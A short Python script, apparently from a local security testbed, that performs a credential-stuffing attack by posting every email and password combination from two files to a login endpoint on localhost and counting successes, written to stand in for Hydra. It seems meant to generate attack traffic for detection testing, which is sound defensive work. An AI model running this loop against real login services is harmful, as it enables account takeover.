"""
Real credential-stuffing attack, done with plain Python instead of Hydra.

Hydra's http-post-form module refuses to run against a server that returns
a genuine HTTP 401 (it assumes that means real HTTP Basic Auth). Since our
server correctly returns real 401s, we do the same attack pattern -- many
email/password combinations tried in quick succession from one source --
directly with Python's requests library. This is still a real attack
against your real running server; it just doesn't route through Hydra.

Run from the testbed folder (Windows PowerShell, NOT WSL2, since it needs
the same requests package your other scripts use):
    pip install requests
    python credential_stuffing_real.py
"""
import requests

TARGET = "http://localhost:9000"  # run this one from Windows directly, not WSL2

with open("emails.txt") as f:
    emails = [line.strip() for line in f if line.strip()]
with open("passwords.txt") as f:
    passwords = [line.strip() for line in f if line.strip()]

session_id = "sess_credstuff_attacker"
attempts = 0
successes = 0

for email in emails:
    for password in passwords:
        try:
            r = requests.post(
                f"{TARGET}/auth/login",
                json={"email": email, "password": password},
                headers={"X-Session-Id": session_id},
                timeout=5,
            )
            attempts += 1
            if r.status_code == 200:
                successes += 1
        except requests.exceptions.RequestException as e:
            print(f"Request failed: {e}")

print(f"\nDone. {attempts} attempts made, {successes} succeeded (should be a small number).")
print("Real 401/200 responses have been logged to testbed_logs.csv")